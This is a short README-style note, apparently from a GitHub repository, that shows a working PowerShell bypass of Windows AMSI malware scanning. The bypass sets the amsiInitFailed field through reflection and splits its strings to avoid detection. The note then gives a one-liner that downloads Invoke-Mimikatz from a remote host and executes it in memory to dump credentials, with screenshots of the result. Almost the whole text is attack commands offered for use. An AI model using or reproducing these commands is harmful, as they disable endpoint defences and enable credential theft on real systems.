
## Before AMSI
<img width="1467" height="197" alt="image" src="https://github.com/user-attachments/assets/fa75f4db-d15c-42ec-80df-9494614c15b9" />

## Amsi Bypass

`$w = 'System.Management.Automation.A';$c = 'si';$m = 'Utils'`
`$assembly = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $w,$c,$m))`
`$field = $assembly.GetField(('am{0}InitFailed' -f $c),'NonPublic,Static')`
`$field.SetValue($null,$true)`

Test Mimikatz

` iex (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/BC-SECURITY/Empire/master/empire/server/data/module_source/credentials/Invoke-Mimikatz.ps1')`

`Invoke-Mimikatz -command coffee`

<img width="1852" height="528" alt="image" src="https://github.com/user-attachments/assets/fca42239-b193-4bb0-b746-5052ed5788bc" />

